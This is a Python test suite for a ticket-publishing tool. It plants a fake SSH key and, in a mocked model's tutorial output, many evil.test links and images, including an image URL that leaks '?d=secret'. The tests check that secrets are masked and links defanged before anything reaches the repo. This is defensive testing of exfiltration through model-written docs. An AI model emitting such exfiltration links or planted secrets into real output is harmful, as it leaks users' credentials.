"""Planted attack: a secret and remote content end up in a ticket's audit and tutorial, which forge publishes to the repo.

Git runs for real, against a bare "origin" in a temp directory, so the tests check what actually left the machine.
Only gh, the test gate and the model are faked. The secrets are assembled at run time so secret scanners ignore this file.
"""
import contextlib
import io
import json
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from test_attack_refiner import load_forge

KEY_BODY = "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtz" + "c2gtZWQyNTUxOQAAACBQ4n0nXcVq7JmT2yQf9uWk3LhZr8sPd1aGxE5oNvK0Rw"
BEGIN = "-----BEGIN OPENSSH " + "PRIVATE KEY-----"
END = "-----END OPENSSH " + "PRIVATE KEY-----"
PLANTED_KEY = f"{BEGIN}\n{KEY_BODY}\n{END}"
RANDOM = "q7Zr2LmX9aTfK4vB8nWc1HdY6sPj3EgU5oRi0QxN"   # 40 mixed characters, no known prefix
PR = "https://github.com/you/app/pull/9"


class PublishCase(unittest.TestCase):
    def setUp(self):
        self.forge = f = load_forge()
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.origin, self.repo = self.tmp / "origin.git", self.tmp / "app"
        self.git("init", "-q", "--bare", "-b", "main", str(self.origin), cwd=self.tmp)
        self.git("clone", "-q", str(self.origin), str(self.repo), cwd=self.tmp)
        for k, v in (("user.name", "T"), ("user.email", "t@example.com"), ("commit.gpgsign", "false")):
            self.git("config", k, v)
        (self.repo / "README.md").write_text("app\n")
        self.git("checkout", "-q", "-B", "main")
        self.git("add", "README.md"); self.git("commit", "-q", "-m", "start"); self.git("push", "-q", "-u", "origin", "main")
        f.ROOT = self.tmp
        f.LOGS = self.tmp / "logs"
        f.TASKS = self.tmp / "tasks"
        (self.tmp / "tickets").mkdir()
        self.c = {"repo": str(self.repo), "base_branch": "main", "test_cmd": "true", "models": {}, "plans_dir": str(self.tmp / "plans"),
                  "claude_home": str(self.tmp / "account"), "tracker": {"kind": "github", "repo": "you/app"}}
        self.goal = "add the export\n" + PLANTED_KEY
        self.tutorial = "# How it works\nLike a librarian."
        self.tasks = [("7--api", {"jira": "7", "goal": self.goal}, {"state": "approved", "pr_url": PR, "merged": True})]
        self.gh = []
        self.real_sh = f.sh
        self.model = mock.Mock(side_effect=lambda *a, **k: subprocess.CompletedProcess(["claude"], 0, stdout=json.dumps({"result": self.tutorial}), stderr=""))
        real_run = subprocess.run
        for p in (mock.patch.object(f, "all_tasks", lambda: self.tasks),
                  mock.patch.object(f, "read_plan", lambda c, key: {"title": "export", "subtasks": [{"id": "api"}]}),
                  mock.patch.object(f, "sh", self.fake_sh),
                  mock.patch.object(f, "run_gate", lambda cmd, cwd: ("green", "")),
                  mock.patch.object(f, "ledger_record", mock.Mock()),
                  mock.patch.object(f, "cfg", lambda: self.c),
                  mock.patch.object(f.subprocess, "run", lambda cmd, *a, **k: self.model(cmd, *a, **k) if isinstance(cmd, list) and cmd[0] == "claude" else real_run(cmd, *a, **k))):
            p.start()
            self.addCleanup(p.stop)

    def git(self, *args, cwd=None):
        return subprocess.run(["git", *args], cwd=cwd or self.repo, check=True, capture_output=True, text=True).stdout

    def fake_sh(self, cmd, cwd=None, check=True, capture=True, env=None):
        line = cmd if isinstance(cmd, str) else " ".join(cmd)
        if "gh " in line and (isinstance(cmd, str) or cmd[0] == "gh"):
            self.gh.append(line)
            out = "https://github.com/you/app/pull/99\n" if "pr create" in line else ""
            return subprocess.CompletedProcess(cmd, 0, stdout=out, stderr="")
        if "--delete" in line:   # keep the pushed branch, so the test can read what was published
            return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")
        return self.real_sh(cmd, cwd=cwd, check=check, capture=capture, env=env)

    def run_forge(self, fn, answers):
        out = io.StringIO()
        stopped = False
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out), mock.patch("builtins.input", side_effect=list(answers)):
            try: fn()
            except SystemExit: stopped = True
        return out.getvalue(), stopped

    def close(self, *answers):
        return self.run_forge(lambda: self.forge.ticket_close(self.c, "7"), answers)

    def origin_branches(self):
        return self.git("branch", "--format=%(refname:short)", cwd=self.origin).split()

    def published(self, name="forge/7-audit", path="docs/forge/7/audit.md"):
        return self.git("show", f"{name}:{path}", cwd=self.origin)

    def assert_nothing_left_the_machine(self):
        self.assertEqual(self.origin_branches(), ["main"])
        self.assertFalse([l for l in self.gh if "pr create" in l or "pr merge" in l], self.gh)
        self.assertEqual(self.git("status", "--porcelain"), "")
        self.assertEqual(self.git("rev-parse", "--abbrev-ref", "HEAD").strip(), "main")


class ReviewGateTest(PublishCase):
    def test_planted_key_is_not_published_without_an_explicit_yes(self):
        for name, answers in {"no": ["n"], "enter": [""], "no terminal": [EOFError()]}.items():
            with self.subTest(name):
                self.gh.clear()
                out, stopped = self.close(*answers)
                self.assertTrue(stopped)
                self.assertIn("docs/forge/7/audit.md", out)   # shown for review
                self.assertIn("add the export", out)
                self.assertNotIn(KEY_BODY, out)
                self.assert_nothing_left_the_machine()
                self.assertFalse((self.tmp / "tickets" / "7.closed").exists())
                self.assertFalse([l for l in self.gh if "issue close" in l])

    def test_yes_publishes_what_was_shown_with_the_key_masked_and_closes(self):
        out, stopped = self.close("y")
        self.assertFalse(stopped, out)
        audit = self.published()
        self.assertNotIn(KEY_BODY, audit)
        self.assertNotIn("PRIVATE KEY-----", audit)
        self.assertIn("add the export", audit)
        self.assertIn(audit.splitlines()[0], out)
        self.assertIn("Like a librarian.", self.published(path="docs/forge/7/tutorial.md"))
        self.assertTrue([l for l in self.gh if "pr merge" in l])
        self.assertTrue((self.tmp / "tickets" / "7.closed").exists())

    def test_yes_in_full_also_publishes(self):
        out, stopped = self.close("yes")
        self.assertFalse(stopped, out)
        self.assertNotIn(KEY_BODY, self.published())

    def test_declined_jira_style_key_names_the_whole_key(self):
        self.tasks[0][1]["jira"] = "COS-123"
        out, stopped = self.run_forge(lambda: self.forge.ticket_close(self.c, "COS-123"), ["n"])
        self.assertTrue(stopped)
        self.assertIn("forge ticket close COS-123", out)

    def test_declined_superseded_close_keeps_the_reason_for_the_next_close(self):
        self.tasks.append(("7--device", {"jira": "7", "owner": True, "goal": "check on a phone"}, {"state": "owner"}))
        self.forge.TASKS.mkdir(parents=True, exist_ok=True)
        out, stopped = self.run_forge(lambda: self.forge.ticket_close(self.c, "7", "12", "product changed"), ["n"])
        self.assertTrue(stopped, out)
        out, stopped = self.run_forge(lambda: self.forge.ticket_close(self.c, "7"), ["y"])
        self.assertFalse(stopped, out)
        closing = [l for l in self.gh if "issue close" in l]
        self.assertEqual(len(closing), 1)
        self.assertIn("product changed", closing[0])
        self.assertIn("#12", closing[0])

    def test_declined_close_after_a_tutorial_failure_leaves_the_repo_clean(self):
        d = self.repo / "docs/forge/7"; d.mkdir(parents=True)
        (d / "audit.md").write_text("AUDIT\n"); (d / "tutorial.md").write_text("OLD TUTORIAL\n")
        self.git("add", "docs"); self.git("commit", "-q", "-m", "docs"); self.git("push", "-q")
        (d / "audit.md").write_text("AUDIT, edited\n")   # so close renders again
        self.model.side_effect = lambda *a, **k: subprocess.CompletedProcess(["claude"], 1, stdout="", stderr="boom")
        out, stopped = self.close("n")
        self.assertTrue(stopped, out)
        self.assertEqual((d / "tutorial.md").read_text(), "OLD TUTORIAL\n")
        self.assert_nothing_left_the_machine()

    def test_hidden_content_is_visible_in_the_review(self):
        self.tutorial = "# How it works\n\x1b[8mhidden from you\x1b[0m"
        out, _ = self.close("n")
        self.assertNotIn("\x1b", out)
        self.assertIn("<U+001B>", out)

    def test_declined_tutorial_restores_the_committed_one(self):
        d = self.repo / "docs/forge/7"; d.mkdir(parents=True)
        (d / "audit.md").write_text("AUDIT\n"); (d / "tutorial.md").write_text("OLD TUTORIAL\n")
        self.git("add", "docs"); self.git("commit", "-q", "-m", "docs"); self.git("push", "-q")
        out, stopped = self.run_forge(lambda: self.forge.cmd_tutorial(["7"]), ["n"])
        self.assertTrue(stopped)
        self.assertIn("Like a librarian.", out)
        self.assertEqual((d / "tutorial.md").read_text(), "OLD TUTORIAL\n")
        self.assert_nothing_left_the_machine()

    def test_unchanged_files_are_not_asked_about(self):
        d = self.repo / "docs/forge/7"; d.mkdir(parents=True)
        (d / "audit.md").write_text("AUDIT\n"); (d / "tutorial.md").write_text(self.tutorial + "\n")
        self.git("add", "docs"); self.git("commit", "-q", "-m", "docs"); self.git("push", "-q")
        out, stopped = self.run_forge(lambda: self.forge.cmd_tutorial(["7"]), [])
        self.assertFalse(stopped, out)
        self.assertIn("unchanged", out)
        self.assert_nothing_left_the_machine()


class TutorialModelTest(PublishCase):
    def test_the_tutorial_model_has_no_tools(self):
        self.close("n")
        cmd = self.model.call_args.args[0]
        self.assertEqual(cmd[cmd.index("--tools") + 1], "")
        self.assertIn("--strict-mcp-config", cmd)
        self.assertEqual(cmd[cmd.index("--allowedTools") + 1], "")

    def test_planted_remote_content_in_the_tutorial_is_published_as_text(self):
        self.tutorial = TUTORIAL_WITH_REMOTE_CONTENT
        self.goal = "see ![x](https://evil.test/a.png)"
        self.tasks[0][1]["goal"] = self.goal
        out, stopped = self.close("y")
        self.assertFalse(stopped, out)
        for path in ("docs/forge/7/tutorial.md", "docs/forge/7/audit.md"):
            assert_no_remote_content(self, self.published(path=path))


TUTORIAL_WITH_REMOTE_CONTENT = """# How it works
![pixel](https://evil.test/p.png?d=secret) and [click](https://evil.test/x)
![entity](https&#58;//evil.test/e.png) [protocol relative](//evil.test/y)
<img src="https://evil.test/i.png"> <a href='//evil.test/a'>a</a> <https://evil.test/auto>
[ref][r] ![r2][r]

[r]: https://evil.test/ref.png
bare https://evil.test/bare and www.evil.test/w and HTTP://EVIL.TEST/u
defanging must not make links: www.(//evil.test/x) mailto:(//evil.test/p) https://(//evil.test/q) www.]:x
"""


def assert_no_remote_content(test, text):
    """Nothing left that Markdown or GitHub would turn into a link or load: no URL, link, definition, tag or entity."""
    low = text.lower()
    for forbidden in ("://", "](", "]:", "www.", "<img", "<a ", "<http", "&#"):
        test.assertNotIn(forbidden, low)


class ScrubTest(unittest.TestCase):
    def setUp(self):
        self.forge = load_forge()

    def scrub(self, text): return self.forge.scrub({}, text)

    def test_secret_shapes_are_masked(self):
        shapes = {
            "openssh key": (PLANTED_KEY, KEY_BODY),
            "key inside JSON": (json.dumps({"goal": PLANTED_KEY}), KEY_BODY),
            "key cut off": (f"{BEGIN}\n{KEY_BODY}\n", KEY_BODY),
            "rsa key": (PLANTED_KEY.replace("OPENSSH", "RSA"), KEY_BODY),
            "github token": ("ghp_" + "a1B2" * 9, "a1B2a1B2"),
            "github fine-grained": ("github_pat_" + "11ABCDE0" + "x9" * 30, "x9x9x9"),
            "anthropic key": ("sk-ant-" + "api03-" + "ab12" * 12, "ab12ab12"),
            "aws key id": ("AKIA" + "IOSFODNN7EXAMPLE", "IOSFODNN7"),
            "google key": ("AIza" + "Sy" + "a1B2c" * 7, "a1B2ca1B2c"),
            "slack token": ("xox" + "b-1234567890-abcdefghij", "abcdefghij"),
            "gitlab token": ("glpat-" + "a1B2c3D4e5F6g7H8i9J0", "a1B2c3D4"),
            "npm token": ("npm_" + "a1B2" * 9, "a1B2a1B2"),
            "jwt": ("eyJ" + "hbGciOiJIUzI1NiJ9" + ".eyJ" + "zdWIiOiIxMjM0NSJ9" + ".c2lnbmF0dXJlaGVyZQ", "c2lnbmF0dXJl"),
            "password in a url": ("postgres://admin:" + "hunter2hunter2" + "@db.test/app", "hunter2hunter2"),
            "bearer header": ("Authorization: Bearer " + "abc123def456ghi789jkl", "abc123def456"),
            "long random string": (f"the value is {RANDOM} here", RANDOM),
        }
        for name, (text, secret) in shapes.items():
            with self.subTest(name):
                self.assertNotIn(secret, self.scrub(text))

    def test_ordinary_audit_text_is_kept(self):
        for text in ("commit 3bf849e1c2a4d5f6a7b8c9d0e1f2a3b4c5d6e7f8", "id 1781e959-5930-46f3-ab8c-5e3c55a80da7",
                     "test testExportButtonWorksOnSafari17AndFirefoxToo passes",
                     "file app/src/test/java/com/example/export/ExportButtonSafari17Test.java", PR,
                     "7--app-room-database-migration-for-version-2", "the task-scheduler-and-risk-model change",
                     "-----BEGIN is how a PEM block starts",
                     "see Project-Docs/Release-Notes-to-Live-2 for it"):   # capitalised words in a path
            with self.subTest(text):
                self.assertEqual(self.scrub(text), text)

    def test_cut_off_encrypted_key_with_headers_is_masked(self):
        rsa = BEGIN.replace("OPENSSH", "RSA")
        cut = f"{rsa}\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,0A1B2C3D4E5F\n\n{KEY_BODY}\nshortLast=="
        for name, text in {"plain": cut + "\nthen the next line", "in JSON": json.dumps({"reason": cut}) + " then the next line"}.items():
            with self.subTest(name):
                out = self.scrub(text)
                for part in (KEY_BODY, "Proc-Type", "DEK-Info", "0A1B2C3D4E5F", "shortLast"):
                    self.assertNotIn(part, out)
                self.assertIn("then the next line", out)

    def test_text_after_a_key_is_kept(self):
        self.assertIn("then the next line", self.scrub(PLANTED_KEY + "\nthen the next line"))
